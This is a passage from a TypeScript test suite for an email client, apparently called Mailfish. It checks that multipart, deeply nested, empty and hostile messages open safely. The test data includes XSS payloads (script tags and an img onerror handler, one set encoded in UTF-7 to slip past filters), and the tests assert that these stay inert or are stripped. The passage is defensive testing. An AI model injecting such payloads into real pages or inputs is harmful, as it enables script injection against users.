  deepEqual([several.mode, several.removed.scripts, several.remoteImages, several.attachments.length], ['html', 1, 1, 0], 'the parts form one message');
  const joined = await documentOf(engine, several, 'several parts');
  equal(joined.seen.text.replace(/\s+/g, ' ').trim(), 'FIRST SECOND INLINE <b>TEXT</b> PART', 'all parts are shown, text parts as text');
  equal(joined.seen.tags.filter((tag) => tag === 'body' || tag === 'html').length, 2, 'in one document');

  // A character set made for smuggling markup past filters (UTF-7) is not decoded at all.
  const smuggled = '+ADw-script+AD4-alert(1)+ADw-/script+AD4-+ADw-img src+AD0-x onerror+AD0-alert(2)+AD4-';
  const fourth = await deliver(rawMail(leaf('text/html; charset=utf-7', `<p>before</p>${smuggled}`), { subject: `=?utf-7?Q?${smuggled.slice(0, 40)}?=` }));
  const utf7 = await engine.rpc('mail.open', fourth.ref, OPEN);
  equal(utf7.meta.subject, smuggled.slice(0, 40), 'in the subject it stays what it is: text');
  const utf7Doc = await documentOf(engine, utf7, 'UTF-7');
  equal(utf7Doc.seen.text.trim(), `before${smuggled}`, 'and in the message as well');
  for (const view of [asFile, inside, several, utf7]) await engine.rpc('mail.closeView', view.token);
});

test('parts nested deeper than any real message do not take the program down', async () => {
  const { engine, account } = await mailbox();
  const nested = (levels: number): Buffer => {
    let part = leaf('text/plain; charset=utf-8', 'DEEP-TEXT-MARKER');
    for (let i = 0; i < levels; i++) part = multipart('mixed', [part]);
    return rawMail(part, { subject: `Nested ${levels} times` });
  };
  // Twenty levels – far more than forwarding a forwarded forward produces – open like any message.
  const { ref: fine } = await deliver(nested(20));
  const view = await engine.rpc('mail.open', fine, OPEN);
  equal((await documentOf(engine, view, 'twenty levels')).seen.text.trim(), 'DEEP-TEXT-MARKER', 'twenty levels of nesting are read');
  await engine.rpc('mail.closeView', view.token);
  // Two hundred levels are refused by the parser (it stops at 64, on purpose). The message arrives the way it would
  // from a server: listed from its envelope, the source stored as it is.
  const { ref: deep } = await deliver(rawMail(leaf('text/plain; charset=utf-8', 'placeholder'), { subject: 'Nested 200 times' }));
  const index = await engine.core.mail.session(account.id).index('INBOX');
  await engine.core.store.write(mailArea(account.id), index.bodyName(deep.uid), nested(200));
  // Nothing of it is opened – but it is still a message in the folder: the reader is told why, and the source can be read.
  for (const mode of [undefined, 'text', 'html'] as const) {
    const opened = await engine.rpc('mail.open', deep, { ...OPEN, mode });
    const { seen } = await documentOf(engine, opened, `two hundred levels (${mode ?? 'default'})`);
    includes(seen.text, 'Mailfish could not take this message apart', `${mode ?? 'default'}: the reader is told`);
    assert(/nest|depth|level/i.test(seen.text), `${mode ?? 'default'}: and why (${seen.text.slice(0, 120)})`);
    excludes(seen.text, 'DEEP-TEXT-MARKER', 'nothing of the content is shown');
    deepEqual([opened.mode, opened.attachments.length], ['text', 0], 'as a plain note without files');
    await engine.rpc('mail.closeView', opened.token);
  }
  const raw = await engine.rpc('mail.open', deep, { ...OPEN, mode: 'source' });
  includes((await documentOf(engine, raw, 'two hundred levels (source)')).seen.text, 'DEEP-TEXT-MARKER', 'the source can still be read, as text');
  await engine.rpc('mail.closeView', raw.token);
  // Whatever happened, the next message opens as usual.
  const again = await engine.rpc('mail.open', fine, OPEN);
  equal((await documentOf(engine, again, 'after the refusal')).seen.text.trim(), 'DEEP-TEXT-MARKER', 'the program carries on');
  await engine.rpc('mail.closeView', again.token);
});

test('messages that are gone, and requests that make no sense', async () => {
  const { engine, account } = await mailbox();
  await rejects(engine.rpc('mail.open', { accountId: account.id, folder: 'INBOX', uid: 999999 }, OPEN), 'GONE', 'a message that is not in the folder');
  await rejects(engine.rpc('mail.open', { accountId: account.id, folder: 'No such folder', uid: 1 }, OPEN), 'GONE', 'a folder that holds nothing');
  await rejects(engine.rpc('mail.open', { accountId: 'no-such-account', folder: 'INBOX', uid: 1 }, OPEN), 'NOT_FOUND', 'an account that does not exist');
  await engine.rpc('mail.closeView', 'f'.repeat(32)); // closing what is not open is harmless
  // A message without any body.
  const { ref } = await deliver(rawMail({ headers: ['Content-Type: text/plain; charset=utf-8'], body: Buffer.alloc(0) }, { subject: 'Empty' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual([view.mode, view.hasHtml, view.hasText], ['text', false, false], 'an empty message is an empty text');
  const { seen } = await documentOf(engine, view, 'empty message');
  equal(seen.text.trim(), '', 'with nothing in it');
  // A hostile HTML message of several megabytes with absurd nesting opens like any other.
  const heavy = `<p>start</p>${'<div><table><tr><td>'.repeat(4000)}<script>alert(1)</script>deep${'</td></tr></table></div>'.repeat(4000)}<p>end</p>`;
  const { ref: heavyRef } = await deliver(rawMail(leaf('text/html; charset=utf-8', heavy), { subject: 'Heavy' }));
  const heavyView = await engine.rpc('mail.open', heavyRef, OPEN);
  equal(heavyView.mode, 'html', 'a message with absurd nesting opens');
  const heavyDoc = await documentOf(engine, heavyView, 'heavy message');
  includes(heavyDoc.seen.text, 'start', 'and shows what can be shown');
  // Replying to it works as well (the editor gets the same treatment).
  const draft = await engine.rpc('compose.create', 'reply', heavyRef, {});
  includes(draft.html, 'start', 'it can be answered');
  excludes(draft.html, '<script', 'without its script');
  await engine.rpc('compose.discard', draft.id, false);
});
